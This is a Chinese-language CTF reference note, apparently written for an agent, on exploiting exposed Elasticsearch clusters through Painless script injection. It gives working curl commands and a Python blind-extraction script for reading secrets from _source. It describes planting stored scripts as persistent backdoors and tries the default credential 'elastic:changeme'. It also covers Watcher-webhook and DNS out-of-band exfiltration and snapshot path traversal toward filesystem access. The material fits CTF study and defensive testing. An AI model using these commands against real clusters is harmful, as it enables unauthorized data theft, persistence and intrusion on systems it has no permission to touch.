---
title: "CTF Web - Elasticsearch Painless 脚本注入与 RCE"
categories: ["web"]
topics:
  - "Painless 沙箱与 allowlist 边界"
  - "script_fields / script query / runtime_mappings 注入点"
  - "_scripts 存储脚本读写与持久化"
  - "9200 指纹到命令执行的判定链"
  - "无回显下的布尔盲注与带外"
signals:
  - "9200 首页返回 tagline `You Know, for Search` 或响应头 `X-elastic-product: Elasticsearch`"
  - "`GET /` 的 JSON 同时含 name、cluster_name、version.number、lucene_version 四个键"
  - "报错体含 `script_stack`、`ScriptException`、`illegal_argument_exception` 或 `failed to execute script`"
  - "未认证即可 `GET /_cat/indices?v` 并列出索引名"
  - "5601 端口返回 Kibana 页面，路径带 `/app/kibana`、请求头带 `kbn-xsrf`"
  - "`GET /_scripts/<id>` 返回 `found:true` 与 lang 为 painless 的脚本正文"
  - "错误原文含 `Fielddata is disabled on text fields by default`"
  - "响应 JSON 顶层出现 `_shards`、`hits.total.value`、`took` 三个字段"
load_when: "目标开放 9200/9300/5601 或首页为 Elastic 系产品，响应里出现 Painless 或 script_stack，需要判断脚本注入能否执行、如何外带数据、能否升级到命令执行时加载本文"
---

# CTF Web - Elasticsearch Painless 脚本注入与 RCE

> **适用版本**：Elasticsearch 5.0–8.x（Painless 作为默认脚本语言的完整区间）；1.x–2.x 的 MVEL/Groovy 旧链路作为对照单列
> **最后更新**：2026-12-13
> **覆盖**：Painless allowlist 沙箱边界、三类 search 注入点、_scripts 存储脚本读写、9200 指纹到命令执行的判定、无回显带外与 Kibana scripted field
> **参考**：Elasticsearch Painless 官方文档、Painless API Reference、Scripting and security、Stored scripts、Kibana scripted fields

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **判据 1**：9200 首页 JSON 含 `tagline: You Know, for Search` 与 `version.number` → 说明 REST 层未认证可达；版本号直接决定 allowlist 内容与默认认证策略，先记录再谈利用。
- **判据 2**：响应头出现 `X-elastic-product: Elasticsearch` → 7.14+ 与 8.x 的显式产品标识，即使前置 Nginx 改写了 body，也能据此确认后端是 ES 而不是 OpenSearch。
- **判据 3**：`GET /_cat/indices?v` 返回表头 `health status index uuid pri rep docs.count` → 说明未启用 X-Pack Security 或匿名角色被放开，数据面已通，脚本注入的增量价值是读 mapping 之外的字段。
- **判据 4**：返回 `401` 且带 `WWW-Authenticate: Basic`，body 为 `security_exception` → 8.x 默认开启安全（含自签 TLS），先换 `https://` 探，再找凭据或转 Kibana 未授权 API。
- **判据 5**：报错含 `scripts of type [inline] are not allowed` → `script.allowed_types` 不包含 inline，注入点仍在，改走 stored script 或 `_update` 的 `ctx` 路径。
- **判据 6**：报错含 `not a whitelisted type`、`cannot resolve symbol [Runtime]`、`unknown type [java.lang.Class]` → 沙箱在编译期拦截，说明脚本确实被执行引擎接住，但类不在 allowlist，方向从 RCE 转为数据面。
- **判据 7**：报错含 `Fielddata is disabled on text fields by default` → 目标字段是 text 且无 doc_values，`doc['f'].value` 不可用，改用 `params['_source']`。
- **判据 8**：`GET /_scripts/<id>` 能读出正文 → 存储脚本可读，历史脚本里常有硬编码凭据、内网地址，也可被覆盖成后门。
- **判据 9**：9300 开放但 HTTP 探测无响应 → 这是 transport 端口而非 REST，不要用 curl 打，改 9200 或 Java 客户端。
- **判据 10**：5601 返回 Kibana 且能进 Management → scripted field 是等价注入点，权限模型比 ES 松，`kbn-xsrf` 头是区分真假 Kibana 的关键。

看到上述信号后的分支决策：

- 9200 通且 `_cat/indices` 通 → 先 `_mapping` 拿全字段与类型，再发最小 `script_fields` 验证脚本执行。
- 9200 通但 inline 被禁 → 试 `PUT /_scripts/<id>`；写成功则用 `{"script":{"id":...}}` 引用，写失败说明也没有 `manage` 权限。
- 只有 5601 → 走 Kibana：`/api/status` 取版本，Management 建 scripted field，Console 代理绕过入口限制。
- 401/403 → 试镜像默认 `elastic:changeme`（仅 6.x/7.0 官方镜像）、查 `config/elasticsearch.yml` 泄露、从 Kibana 的 `kibana.yml` 取 `elasticsearch.username`。
- 脚本能跑但响应里看不到值 → 布尔盲（`1/0` 报错差分）或带外（Watcher webhook / 版本相关的 `InetAddress`）。
- 出现 `_snapshot` 且能建仓库 → 走 `path.repo` 路径穿越，绕开 Painless 沙箱直接碰文件系统。

按序补测，命中即止：

1. `curl -s http://h:9200/` 取 `version.number`、`build_flavor`、`tagline`。
2. `curl -s 'http://h:9200/_cat/indices?v'` 与 `/_mapping?pretty`，确认可读范围。
3. 最小脚本 `{"size":1,"script_fields":{"x":{"script":{"source":"1+1"}}}}`，看是否 200 且 `fields.x=[2]`。
4. 换 `params['_source']` 读一条文档，确认 `_source` 在脚本上下文可见。
5. `PUT /_scripts/probe` 再 `GET`，判断 stored script 读写权限。
6. `GET /_nodes/settings`、`PUT /_snapshot/r`，判断能否走到文件系统与带外通道。

## 核心知识点

### 1. Painless 沙箱：编译期 allowlist 而非运行时隔离

- Painless 自 5.0 起成为默认脚本语言，取代 MVEL 与 Groovy；语法是 Java 子集，`def` 为动态类型。
- 沙箱是**编译期**的 allowlist：只有 SPI 文件里列出的类、方法、包能被解析，未列出的在编译阶段直接报 `not a whitelisted type`。
- allowlist 文件位于 `modules/lang-painless/src/main/resources/org/elasticsearch/painless/spi/`，常见有 `java.lang.txt`、`java.util.txt`、`java.io.txt`、`java.net.txt`、`java.time.txt`、`java.util.regex.txt`、`org.elasticsearch.txt`。
- 默认**不含** `java.lang.Runtime`、`java.lang.ProcessBuilder`、`java.lang.Class`、`java.lang.reflect.*`、`System.exit`、`sun.misc.Unsafe`；也不允许自定义类、`import`、对任意类 `new`。
- `def` 不是逃逸通道：动态调用最终仍走同一套 method resolution，拿不到 allowlist 外的符号。
- 早期 5.x 的 allowlist 较宽（`java.net.InetAddress` 等曾在列），7.x 起持续收紧；同一段 payload 在不同小版本结果不同。
- `script.allowed_types`（`inline`/`stored`/`none`）与 `script.allowed_contexts`（`search`/`update`/`ingest`/`plugin`）是集群级开关，6.0 引入，默认 `inline,stored` 与全部 context。
- `script.max_compilations_rate` 默认 `75/5m`，限制的是编译频率，不是执行时间；死循环仍可打挂节点。
- 8.x 默认 `xpack.security.enabled: true` 且自签 TLS，未认证的脚本注入面基本关闭；7.x 及更早默认关闭安全。
- 7.11 起不再单独发布 OSS 发行版，`build_flavor: oss` 的实例没有 Watcher/Kibana 联动能力，只剩数据面。

| 版本 | 默认脚本语言 | 默认 X-Pack Security | 脚本注入的现实 |
| --- | --- | --- | --- |
| 1.x | MVEL | 无 | 动态脚本默认开启，直接命令执行 |
| 2.x | Groovy | 无 | Groovy 沙箱，存在逃逸史 |
| 5.0–5.6 | Painless | 关（需装 X-Pack） | inline 可跑，`Runtime` 编译期即失败 |
| 6.x | Painless | 关（6.8 起 basic 免费） | `script.allowed_*` 可配，allowlist 收紧 |
| 7.x | Painless | 关（7.1+ basic 免费） | 未授权注入仍是主战场 |
| 8.x | Painless | 开（TLS + 认证） | 需先拿凭据才能注入 |

### 2. `_search` 上的三类注入点

- `script_fields`：在 hit 里返回计算值，可读 `doc[...]` 与 `params['_source']`，是最常用的读取原语。
- 查询脚本（`script_score`、`function_score`、`script` query）：只能读 `doc`，**不能**读 `_source`，适合做布尔盲。
- `sort` 与 `aggs` 内的 `script`：`_script` 排序、`terms` 聚合里对字段做子串/正则派生。
- 7.11+ 的 `runtime_mappings`：把脚本声明成运行时字段，再被 query/agg 引用，隐蔽性更好且不受部分 WAF 的 `script` 关键字规则拦截。
- 写原语在 `_update`、`_update_by_query`、`_reindex`：`ctx._source.x = ...` 可改文档，可把读到的 secret 搬到公开索引。
- 请求形态：7.x 允许 `GET /_search` 带 body，但反代常丢 body；统一 `POST` + `Content-Type: application/json`，或 `GET /_search?source=<urlencoded>`。
- `script_fields` 的结果在 `hits[].fields` 里，值一律是数组；返回 Map 会被序列化成对象。
- `doc['f'].value` 依赖 doc_values：keyword/numeric/date 默认有，text 没有；字段不存在会抛 `No field found`。
- `params._source` 是惰性 Map，只在 `script_fields` 与 `_update` 上下文完整可见；嵌套字段要用 `['a']['b']`，点号路径取不到。
- 取数时用 `"size":1,"_source":false` 压缩响应，避免大索引把连接拖死。

```http
POST /user/_search?pretty
Content-Type: application/json

{"size":1,"_source":false,
 "script_fields":{"leak":{"script":{"lang":"painless","source":"params['_source']"}}}}
```

### 3. `_scripts` 存储脚本：写、读、持久化

- 写入：`PUT /_scripts/<id>`，body 为 `{"script":{"lang":"painless","source":"...","params":{}}}`；`GET`/`DELETE` 同名端点。
- 存储脚本存放在集群状态里，**重启不丢**，是天然的持久化后门；读取一般需要 `manage` 集群权限。
- 引用方式：`{"script":{"id":"<id>","params":{...}}}`，`id` 与 `inline source` 互斥。
- 6.x 起 stored script 的 `lang` 必须显式给出，5.x 可省略。
- `_scripts` 没有 list API，但部分版本的 `_cluster/state` 元数据段会带出脚本名，业务常用 id（如 `my_init_script`）也值得猜。
- 某些版本 `GET /_scripts/<id>` 会把 source 原样回显，可作为 Kibana 侧的二次 XSS 载荷。
- `script.allowed_types: stored` 时 inline 被拒但 stored 仍可用，这是绕过 inline 限制的常见路线。
- 删除脚本后引用它的查询会 404 `script_not_found`，可反推业务是否依赖某个脚本。
- 存储脚本的 `params` 只是默认值，调用时可被请求体覆盖，便于做参数化盲注。

```bash
# 先落盘请求体，避免 shell 引号把 params['_source'] 吃掉
cat > p.json <<'EOF'
{"script":{"lang":"painless","source":"params['_source']"}}
EOF
curl -s -XPUT 'http://h:9200/_scripts/backdoor' -H 'Content-Type: application/json' -d @p.json
curl -s 'http://h:9200/_scripts/backdoor?pretty'
```

### 4. 从脚本到命令执行：可用原语与版本差异

- 5.0 之后 Painless 默认没有 `Runtime`/`ProcessBuilder`/反射，Groovy 时代的 `java.lang.Runtime.getRuntime().exec(...)` 在编译期就失败。
- `Class.forName` 同样不可用：`java.lang.Class` 不在 allowlist，`getClass()` 也未开放；"用 Class.forName 绕沙箱"只在 1.x/2.x 的 Groovy/MVEL 语境成立。
- 新版把 `java.lang.Runtime` 相关条目从 SPI 文件中移除后，连"先取 Class 再反射"的中间步骤都无从开始，别再照抄老 payload。
- 真正稳定的命令执行通常不在 Painless 本身，而在 ES 的其它面：snapshot 仓库的 `path.repo` 路径穿越、Watcher 的 `webhook`/`script` 动作、Kibana/Logstash 配套服务、容器内可写的插件目录。
- snapshot 路线：`PUT /_snapshot/repo` 配 `{"type":"fs","settings":{"location":"..."}}`，需要 `path.repo` 白名单；老版本对 `../` 过滤不严，可读写白名单外路径。
- `_nodes/settings` 能读出 `path.repo`、`script.allowed_types`、JVM 与堆参数，是判断"能不能落地"的最快入口。
- Watcher（X-Pack）：`PUT /_watcher/watch/x` 的 `webhook` action 可向任意 URL 发 POST，是无回显时最稳的带外通道，需要 `manage_watcher`。
- 若 ES 跑在容器且挂载了 `docker.sock` 或 privileged，任意文件写等价于宿主机命令执行。
- 版本判定优先级：`version.number` > `build_flavor`/`build_type` > 报错文案；`distribution` 字段可区分 OSS 与 default 发行版。

### 5. Kibana scripted field 与面板侧注入

- Kibana 的 scripted field 本质就是 Painless，绑定在 index pattern 上，作为 saved object 持久化在 `kibana_index`。
- 创建路径：Management → Index Patterns → Scripted fields → Add；API 形态随大版本变化（6.x `POST /api/kibana/index_patterns/...`，7.x `POST /api/saved_objects/index-pattern/<id>`，8.x `POST /api/data_views/data_view`）。
- 权限模型比 ES 松：能进 Kibana 且能改 index pattern 就能执行脚本，不要求 ES 的 `manage` 权限。
- 脚本字段会出现在 Discover 表格里，是天然的"回显窗口"；也可在 Visualization 里聚合成 `_source` 内容。
- Kibana 的 Console 走 `/api/console/proxy`，能把任意 ES 请求转发过去，绕过前端入口限制，`kbn-xsrf: true` 头必须带。
- 旧版 Kibana 的 Timelion/原型链问题属于另一条链，见 `web-kibana`，本文只用 scripted field 做 Painless 落地。
- 8.x 需要 space + role，`data_view` 相关 API 需要 `indexPatterns` 权限；6.x 的 API 前缀与 7.x 完全不同，别混用。
- 面板侧脚本执行失败时错误直接显示在 Discover 的 toast 里，比 ES 侧的 `script_stack` 更好读，适合先在这里调通语法。

### 6. 无回显时的带外与盲判

- 布尔盲：`script_fields` 里 `if (cond) { 1/0 }` 触发 `ArithmeticException`，用 400 与 200 的差分做 oracle；条件走 `params` 传入可复用编译结果。
- 时间盲不可靠：Painless 没有 `sleep`，`while(true)` 是把节点打挂而不是延时返回，别用来做时序判断。
- DNS 带外：部分 5.x/6.x 的 allowlist 含 `java.net.InetAddress.getByName(String)`，可解析 `<hex>.dnslog` 子域；7.x 之后基本移除，先在目标上用 `getByName('127.0.0.1')` 试探再打。
- HTTP 带外：Painless 没有 socket，走 Watcher webhook 或 Kibana Console 转发到自己的 listener。
- 写回带外：`_update_by_query` 把读到的值写进一个公开可读的新索引，再从 `_search` 读回，适合完全无报错回显的场景。
- 带外请求会拖慢查询，用 `timeout`、`terminate_after` 限制影响面。
- 若连报错都被吞，可把 payload 塞进字段名，靠 `_field_caps` 或 `_mapping` 的差异间接确认执行。
- `_count` 端点比 `_search` 更轻，做大规模布尔盲时优先用它跑脚本查询。

```python
# 布尔盲：条件为真时 1/0 抛异常，用 HTTP 状态差分取字符
import requests
def oracle(expr, idx="user"):
    body = {"size": 0, "query": {"bool": {"filter": [{"script": {"script": {
        "lang": "painless",
        "source": "if (params.c) { 1/0 } return true;",
        "params": {"c": expr}}}}]}}}
    r = requests.post(f"http://h:9200/{idx}/_count", json=body, timeout=10)
    return r.status_code != 200          # 真 -> 异常 -> 非 200
```

## 攻击链与解题流程

### Step 1 指纹与暴露面确认

**目的**：锁定版本、认证状态与可用 API，明确沙箱边界在哪一档。
**命令**：`curl -s http://h:9200/ | jq '{v:.version.number,f:.build_flavor,t:.tagline}'; curl -s 'http://h:9200/_cat/indices?v'`
**失败分支**：9200 无响应 → 依次试 9300（transport，非 HTTP）、5601、9000（反向代理映射的同一实例，用首页 JSON 确认）；401 → 转 `https:// -k` 与 Kibana 未授权 API。

### Step 2 枚举数据面

**目的**：拿到索引名、字段类型、样本文档，决定用 `doc` 还是 `_source` 读。
**命令**：`curl -s 'http://h:9200/<idx>/_mapping?pretty'; curl -s 'http://h:9200/<idx>/_search?size=1&pretty'`
**失败分支**：mapping 403 → 用 `GET /<idx>/_field_caps?fields=*` 探测字段；索引名未知 → `_cat/indices`、`_aliases`、通配 `*`；全被拒 → 转 Kibana 的 index pattern 页面读字段名。

### Step 3 建立脚本执行

**目的**：用最小 payload 证明 inline 脚本可跑，并确定结果落在响应的哪个键。
**命令**：`curl -s -XPOST 'http://h:9200/_search' -H 'Content-Type: application/json' -d '{"size":1,"script_fields":{"x":{"script":{"source":"1+1"}}}}'`
**失败分支**：403 `scripts of type [inline] are not allowed` → `PUT /_scripts/probe` 转 stored；`not a whitelisted type` → 换 `params` 传值或改写语法；200 但 `fields` 为空 → 检查 `size` 与 `_source` 开关。

### Step 4 外带数据与提权

**目的**：把 `_source` 里的 secret、mapping 之外的字段、其它索引内容取出并落地。
**命令**：`curl -s -XPOST 'http://h:9200/user/_search' -H 'Content-Type: application/json' -d '{"size":100,"_source":false,"script_fields":{"l":{"script":{"source":"params['_source']"}}}}' | jq '.hits.hits[].fields'`
**失败分支**：`_source` 被 disable → 改 `doc['f'].value` 逐字段取；字段被 `_source` 过滤 → `_update_by_query` 复制到自建索引再读；仍无回显 → 布尔盲或 Watcher 带外。

### Step 5 落地判定

**目的**：判断是"仅数据面"还是能碰到文件系统/命令执行，给出带证据的结论。
**命令**：`curl -s 'http://h:9200/_nodes/settings?pretty' | jq '.nodes[].settings.path.repo'; curl -s -XPUT 'http://h:9200/_snapshot/r' -H 'Content-Type: application/json' -d '{"type":"fs","settings":{"location":"/tmp/r"}}'`
**失败分支**：`repository_verification_exception`/`path.repo` 未配置 → 放弃 snapshot，转 Watcher webhook、Kibana Console、或凭据复用到 SSH；全不通则定级为信息泄露并写清边界。

## 常见变体与绕过

- **inline 被禁、stored 可写**：`script.allowed_types: stored`；判据是 inline 返回 `scripts of type [inline] are not allowed`，而 `GET /_scripts/<id>` 返回 200。
- **text 字段无 doc_values**：`doc['f'].value` 报 `Fielddata is disabled`；换成 `params['_source']['f']` 后同一请求 200。
- **`_source` 关闭**：索引开了 `"_source": {"enabled": false}`；只能靠 `doc` + `_field_caps` 逐字段拼，响应里不会再出现原文。
- **GET 带 body 被反代丢**：`GET /_search` 返回 400 或空命中；改 POST，或 `GET /_search?source=%7B...%7D`。
- **8.x 默认 TLS + 认证**：明文 9200 直接 reset；换 `https://h:9200 -k`，返回 `security_exception` 后再找凭据。
- **OSS 发行版**：`build_flavor: oss`，无 Watcher 与内置 Kibana；只剩数据面，带外要靠外部 listener + Console。
- **runtime_mappings（7.11+）**：脚本声明为运行时字段，某些 WAF 只查 `script` 键；判据是响应 `hits` 里多出该字段。
- **`_update_by_query` 写入**：`ctx._source` 可写，适合把 secret 搬到公开索引；判据是目标索引 `_count` 增加。
- **Watcher webhook 带外**：`PUT /_watcher/watch/x` 配 `webhook` action；判据是自家 listener 收到对应 POST 与 body。
- **Kibana scripted field**：面板侧执行，不经过 ES 的脚本白名单入口；判据是 Discover 表格出现新列。
- **`_sql` 接口（7.x）**：`POST /_sql?format=json` 可 `SELECT`，脚本能力受限；判据是响应含 `columns`/`rows`。
- **快照路径穿越**：`location` 里塞 `../../` 读写白名单外文件；判据是 `PUT /_snapshot/r/_snapshot/s` 返回 `accepted`。

## 工具与脚本模板

1. `curl -s -H 'Content-Type: application/json' -d @p.json` — 统一用文件传 body，避免 shell 引号与转义问题。
2. `jq '.hits.hits[].fields'` — 从脚本字段结果里直接抽值，盲注时配 `-r` 输出纯文本。
3. `nmap -Pn -p9200,9300,5601,9000 --script=banner` — 先确认端口角色，9300 是 transport 不返回 HTTP。
4. `ffuf -u http://h:9200/FUZZ -w api.txt` — 枚举 `_cat`、`_nodes`、`_scripts`、`_snapshot` 等 API 名（ES 无目录概念，字典要按 API 写）。
5. `elasticsearch-py`：`Elasticsearch(['h:9200']).search(index='user', script_fields={...})` — 循环盲注时省去手拼 JSON。
6. `curl -s 'http://h:9200/<idx>/_field_caps?fields=*'` — 不知 mapping 时的字段发现入口。
7. `Burp Suite Repeater` — 改 JSON 观察 `script_stack`，比命令行更快定位编译错误。
8. `Turbo Intruder` — 大并发布尔盲注与竞态，注意 `script.max_compilations_rate` 会限流。
9. `curl -H 'kbn-xsrf: true' -XPOST 'http://k:5601/api/console/proxy?path=_search&method=POST' -d @p.json` — 借 Kibana 转发 ES 请求。
10. `docker run --rm -p9200:9200 -e discovery.type=single-node elasticsearch:7.17.9` — 本地复现 allowlist 行为。
11. `git clone --depth 1 https://github.com/elastic/elasticsearch` 后读 `modules/lang-painless/.../spi/*.txt` — 精确确认某版本白名单。
12. `curl -s 'http://h:9200/_nodes/stats/script'` — 看编译次数与失败原因，判断 payload 是否被沙箱拦下。

```python
#!/usr/bin/env python3
# 依赖：requests。用途：用 script_fields 逐字符盲取 _source 中的 secret 字段
import requests, string
H, IDX, FIELD = "http://127.0.0.1:9200", "user", "secret"

def ok(expr):
    body = {"size": 1, "_source": False, "script_fields": {"x": {"script": {
        "lang": "painless",
        "source": f"if ({expr}) {{ 1/0 }} return 1;"}}}}
    r = requests.post(f"{H}/{IDX}/_search", json=body, timeout=10)
    return r.status_code != 200          # 条件为真 -> 除零异常 -> 非 200

def leak():
    out = ""
    for i in range(64):
        if not ok(f"params['_source']['{FIELD}'].length() > {i}"):
            break
        for c in string.printable[:95]:
            if ok(f"params['_source']['{FIELD}'].substring({i},{i+1}) == '{c}'"):
                out += c
                break
    return out

print(repr(leak()))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `doc['x'].value` 报 fielddata disabled | text 字段无 doc_values | 改 `params['_source']['x']`，或先对该字段开 fielddata |
| `1+1` 返回 200 但 `fields` 为空 | `size` 为 0，或结果在 `hits[].fields` 里没取 | 加 `"size":1`，用 `jq '.hits.hits[].fields'` 读 |
| `GET /_search` 的 body 丢失 | 反代/客户端丢弃 GET body | 改 POST，或 `?source=` 传 URL 编码后的 JSON |
| 401 且带 `WWW-Authenticate: Basic` | 8.x 默认开启安全 | 换 `https:// -k`，再找凭据或走 Kibana |
| `InetAddress` 报 cannot resolve symbol | 7.x+ allowlist 已移除该类 | 改 Watcher webhook 或写回索引做带外 |
| `_update_by_query` 409 conflict | 版本冲突或字段类型不匹配 | 加 `?conflicts=proceed`，先建好目标 mapping |
| stored script 引用 404 | id 未写成功或 `script.allowed_types` 无 stored | 先 `PUT /_scripts/<id>` 并 `GET` 确认 |
| payload 里单引号/中文报 `unexpected character` | JSON 转义与 Painless 字符串规则冲突 | 用 `-d @p.json`，字符串内用 `\"` 或 unicode 转义 |

验证：

- 验证：最小 payload 返回 `"fields":{"x":[2]}` 才算脚本执行成立，200 但空 `fields` 不算。
- 验证：`_cat/indices` 与 `_mapping` 都能读，才能声称"未授权"；只有首页可读只是 banner 泄露。
- 验证：带外必须在自家 DNS/HTTP 日志里看到对应子域或请求体，才算通道打通，页面 200 不算。
- 验证：`_nodes/settings` 里 `script.allowed_types` 明确含 inline，才能排除"配置禁用"这一解释。
- 验证：`PUT /_snapshot/<repo>` 返回 `acknowledged:true` 且后续 `_snapshot/<repo>/<snap>` 能建，才算文件系统路线成立。

## 进阶方向

1. 自建 5.6、6.8、7.17、8.x 四套镜像，对同一批 payload 做矩阵测试，画出 `java.net.InetAddress`、`java.nio.file` 等类的版本可见性表。
2. 读 `modules/lang-painless` 的 `PainlessLookupBuilder` 与 SPI 加载逻辑，验证"动态 `def` 不能绕过 allowlist"的边界条件。
3. 研究 `_snapshot` 的 `path.repo` 校验在新版具体拦在哪一层（仓库插件、`Environment` 还是文件系统抽象），找出仍可穿越的组合。
4. 组合 Watcher 的 `webhook`、`index`、`logging` 三种 action，做无回显条件下的分块外带。
5. 对比 Kibana 6/7/8 的 index-pattern saved object 结构，找出能绕过前端校验直接写入 scripted field 的 API 形态。
6. 量化 `script.max_compilations_rate` 对盲注吞吐的影响，设计少编译、多参数的 payload 复用策略。
7. 容器场景：ES 挂载的 `plugins/` 可写时，能否通过插件描述符在重启后加载代码，验证 `plugin-descriptor.properties` 的校验点。
8. 检测对抗：`X-elastic-product` 头、`_cat` 访问日志、`xpack.security.audit` 在真实环境中的可见性差异。

## 参考来源

- Elasticsearch 官方文档：Scripting and security，https://www.elastic.co/guide/en/elasticsearch/reference/current/modules-scripting-security.html （访问于 2026-12-13）
- Elasticsearch 官方文档：Painless 语言，https://www.elastic.co/guide/en/elasticsearch/reference/current/modules-scripting-painless.html （访问于 2026-12-13）
- Painless API Reference，https://www.elastic.co/guide/en/elasticsearch/painless/current/painless-api-reference.html （访问于 2026-12-13）
- Elasticsearch 官方文档：Stored scripts，https://www.elastic.co/guide/en/elasticsearch/reference/current/modules-scripting-stored-scripts.html （访问于 2026-12-13）
- Elasticsearch 官方文档：Script fields，https://www.elastic.co/guide/en/elasticsearch/reference/current/modules-scripting-fields.html （访问于 2026-12-13）
- Elasticsearch 官方文档：Shared file system repository，https://www.elastic.co/guide/en/elasticsearch/reference/current/snapshots-filesystem-repository.html （访问于 2026-12-13）
- Kibana 官方文档：Scripted fields，https://www.elastic.co/guide/en/kibana/current/scripted-fields.html （访问于 2026-12-13）
- Elasticsearch 源码：Painless 模块与 SPI 白名单，https://github.com/elastic/elasticsearch/tree/main/modules/lang-painless （访问于 2026-12-13）
